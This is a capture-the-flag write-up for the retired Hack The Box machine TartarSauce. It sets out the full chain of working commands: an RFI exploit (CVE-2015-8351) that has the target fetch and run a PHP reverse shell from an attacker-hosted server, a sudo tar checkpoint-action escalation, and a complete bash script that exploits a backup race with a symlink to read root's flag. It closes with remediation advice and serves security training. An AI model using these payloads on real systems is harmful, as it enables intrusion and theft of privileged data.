# Hack The Box — TartarSauce

**Platform:** Hack The Box
**Status:** Retired — safe to publish per HTB policy (released 12 May 2018)
**Difficulty:** Medium (officially rated)
**OS:** Linux
**Target IP:** 10.10.10.88
**Skills:** Directory/content discovery against a deliberately obfuscated web app, CVE-2015-8351 (Gwolle Guestbook WordPress plugin RFI), `sudo tar` GTFOBins privilege escalation, TOCTOU (time-of-check-to-time-of-use) race condition against a backup script, symlink-based arbitrary file read as root
**Redaction note:** Flag contents are replaced with `[REDACTED]` below. The method and every command stay fully visible and reproducible.

## Summary
TartarSauce is a Linux box built almost entirely around misdirection: the visible WordPress install is a deliberate dead end, with its most "interesting" plugin's version number intentionally forged to throw off automated scanners. The real entry point is a vulnerable plugin hiding behind that forged version string, exploited via a known, unauthenticated remote file inclusion bug to get code execution as `www-data`. A passwordless `sudo` rule over `tar` provides a textbook GTFOBins escalation to a second user, `onuma`, and the final jump to root exploits a classic TOCTOU race condition in a scheduled backup script — abusing the window between the script creating its backup archive and later re-verifying its contents to smuggle in a malicious symlink.

## Enumeration

### Nmap
A full-port scan found a single open port:

| Port | Service | Notes |
|---|---|---|
| 80/tcp | HTTP (Apache 2.4.18) | Only service exposed — the entire attack surface is the web application; `robots.txt` lists 5 disallowed paths, which Nmap's `http-robots.txt` script flags directly in scan output |

A single-port, web-only box means directory/content enumeration isn't optional reconnaissance here — it *is* the enumeration phase, since there's no secondary service (SSH, SMB, etc.) to fall back on if the web app proves to be a dead end.

### Web enumeration and the "troll" plugin
The site root renders ASCII art with no functional content; a page-source comment ("carry on nothing to see here") is itself a strong signal that the author expects — and is mocking — a player who stops looking at the surface level. Directory brute-forcing turned up two paths:
- `/webservices` — leads to a nested WordPress install at `/webservices/wp/`
- `/wp` — a separate, broken-looking WordPress instance at the site root, whose page source contains a malformed feed URL (`http:/10.10.10.88/...`, missing a slash after the scheme). This malformed URL is a deliberate red herring: "fixing" it with a Burp Match & Replace rule and re-requesting only ever returns a 404, meaning the effort spent chasing it is wasted — the real WordPress install is the nested one at `/webservices/wp`, not this one.

Running `wpscan` against the genuine install enumerated three plugins — `akismet`, `brute-force-login-protection`, and `gwolle-gb` (reported at v2.3.10) — none of which look exploitable at the version wpscan reports. The plugin's own `readme.txt`, however, tells a different story: it explicitly states the version string was changed from 1.5.3 to 2.3.10 specifically to defeat automated vulnerability scanners like wpscan. This is the box's core "trick" — it isn't a technical vulnerability in WordPress or wpscan, it's a reminder that any version number reported by a scanner is only as trustworthy as the metadata it reads, and that metadata is fully attacker (or in this case, box-author) controlled. Reading the actual plugin changelog/readme content, rather than trusting the scanner's parsed version field, is what breaks the troll.

## Initial Access

### CVE-2015-8351 — Gwolle Guestbook Remote File Inclusion
Gwolle Guestbook 1.5.3 and earlier contains an unauthenticated remote file inclusion vulnerability (CVE-2015-8351, CVSS 6.8–9.0 depending on scoring version) in `frontend/captcha/ajaxresponse.php`. The script takes an `abspath` GET parameter and uses it, without validation, to build a path from which it then `include()`s a file named `wp-load.php` — normally meant to resolve to the local WordPress bootstrap file, but with no check that the resulting path is actually local. Supplying a URL instead of a local path turns this into straightforward RFI: the server fetches and executes PHP code from an attacker-controlled host.

```
http://10.10.10.88/webservices/wp/wp-content/plugins/gwolle-gb/frontend/captcha/ajaxresponse.php?abspath=http://10.10.15.99/
```

The vulnerable code appends `wp-load.php` to whatever `abspath` is given, so the attacker-hosted directory needs a file by that exact name — in practice, a PHP reverse shell (e.g. the pentestmonkey payload) saved as `wp-load.php` and served from a local HTTP server:

```
nc -nlvp 9001
curl -s "http://10.10.10.88/webservices/wp/wp-content/plugins/gwolle-gb/frontend/captcha/ajaxresponse.php?abspath=http://10.10.15.99/"
```

The request triggers the target to fetch and execute the hosted shell, landing a connection back as `www-data` — the web server's own low-privilege service account, since the code runs inside the PHP/Apache process.

```
Flag (user-adjacent foothold; no user.txt accessible yet as www-data)
```

### Escalating to onuma via `sudo tar`
Enumeration as `www-data` revealed a passwordless `sudo` rule permitting `/bin/tar` as the user `onuma`. `tar` is a GTFOBins-documented sudo-escalation vector because its `--checkpoint`/`--checkpoint-action` options (intended for progress reporting during long archive operations) can be repurposed to execute an arbitrary command partway through a `tar` invocation:

```
sudo -u onuma tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
```

Setting `--checkpoint=1` forces the checkpoint action to fire after the very first processed file, and `--checkpoint-action=exec=<cmd>` tells `tar` to run that command when the checkpoint triggers — since `tar` itself is running as `onuma` (via `sudo -u onuma`), the spawned `/bin/bash` inherits that same identity. This lands an interactive shell as `onuma` and the user flag.

```
Flag (user.txt): [REDACTED]
```

## Privilege Escalation

### Discovering the `backuperer` job
Process enumeration with `pspy` (run unprivileged, since it reads `/proc` rather than requiring elevated rights) revealed a script firing on a regular interval as root:

```
2018/05/29 07:56:33 CMD: UID=0    PID=24065  | /bin/bash /usr/sbin/backuperer
```

Reading the script showed it performs an onuma-website backup-and-verify cycle: it archives a target web directory (as `onuma`, via its own internal `sudo -u onuma tar`), waits a fixed sleep interval, then re-extracts that same archive into a separate verification path and runs `diff` against the live directory to confirm the backup matches what's currently on disk — logging any discrepancy to an error log that onuma (and by extension, anyone who can read that log) can see.

### Exploiting the race condition
This verify-after-sleep pattern is a textbook TOCTOU (time-of-check-to-time-of-use) race condition: there's a window, bounded by the script's own sleep, between the moment the backup archive is created and the moment it's actually re-opened and checked. Because the archive and the directory it's checked against are both file-system objects an unprivileged user can still manipulate during that window, the verification step can be made to operate on content the attacker controls rather than the content it was meant to validate.

The exploit path:
1. Watch `/var/tmp` for the backup archive to appear (its filename is randomized per run, so the script polls for *any* new hidden file rather than a fixed name).
2. During the script's sleep window, unpack that archive, delete its `robots.txt`, and replace it with a **symlink** pointing at `/root/root.txt`.
3. Re-compress the directory under the original archive filename and put it back in place before the sleep ends.
4. When the script resumes and extracts the tampered archive to run its integrity check, `diff` follows the symlink and dereferences `/root/root.txt` as part of the comparison — and because the check (and the script generating its log) runs as root, the dereferenced file's contents end up written into the script's own output log, which is readable by `onuma`.

```bash
#!/bin/bash
cd /dev/shm

start=$(find /var/tmp -maxdepth 1 -type f -name ".*")
cur=$(find /var/tmp -maxdepth 1 -type f -name ".*")

echo "Waiting for archive filename to change..."
while [ "$start" == "$cur" -o "$cur" == "" ] ; do
    sleep 10
    cur=$(find /var/tmp -maxdepth 1 -type f -name ".*")
done

echo "File changed... copying here"
cp $cur .
fn=$(echo $cur | cut -d'/' -f4)

tar -zxf $fn
rm var/www/html/robots.txt
ln -s /root/root.txt var/www/html/robots.txt

rm $fn
tar czf $fn var
mv $fn $cur
rm $fn
rm -rf var

echo "Waiting for new logs..."
tail -f /var/backups/onuma_backup_error.txt
```

The choice of `robots.txt` as the swapped file isn't arbitrary — it's a small, well-known, harmless-looking filename already present in the backed-up directory tree, so replacing it (rather than injecting a brand-new file the integrity check might flag as simply "missing" instead of "different") is what actually produces a content mismatch that gets written to the log rather than just a generic "extra file" warning.

```
Flag (root.txt, recovered via the backup error log): [REDACTED]
```

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Forged plugin version metadata defeating automated scanning | Plugin `readme.txt` version string deliberately altered, causing `wpscan` to report a false, non-vulnerable version | Treat scanner-reported versions as a starting hint, not ground truth; verify against changelog content, file hashes, or behavior-based fingerprinting for anything high-value |
| CVE-2015-8351 (Gwolle Guestbook RFI) | `abspath` parameter passed unvalidated into a file-include sink in `ajaxresponse.php` | Update past 1.5.4; never pass user-controlled input directly into `include()`/`require()`; disable `allow_url_include` in PHP configuration as defense-in-depth |
| Unrestricted `sudo` on `tar` | Passwordless `sudo` grant on a dual-use archive utility with command-execution side effects (`--checkpoint-action`) | Avoid `sudo` grants on general-purpose utilities; check GTFOBins before approving any sudo rule, and restrict to specific flags/arguments if a grant is unavoidable |
| TOCTOU race in the `backuperer` backup/verify script | Fixed, predictable sleep window between archive creation and re-verification, operating on files an unprivileged user can still modify | Avoid check-then-use patterns on attacker-writable paths; use atomic operations, verify content immediately adjacent to its use (not after a sleep), and validate backups against a checksum computed at creation time rather than re-diffing the live filesystem later |
| Symlink-following during integrity verification | `diff`/extraction logic dereferenced a symlink planted inside the "backed up" archive without restricting link targets | Extract and compare backups with symlink-following disabled, or run integrity checks in a sandboxed/chrooted context that can't resolve paths outside the expected tree |

## Tools Used
- `nmap`
- `gobuster` (directory brute-forcing)
- Burp Suite (Match & Replace)
- `wpscan`
- `curl`, a PHP reverse shell (pentestmonkey-style) hosted via a local HTTP server
- `pspy` (unprivileged process enumeration)
- Custom bash exploit script for the `backuperer` race condition
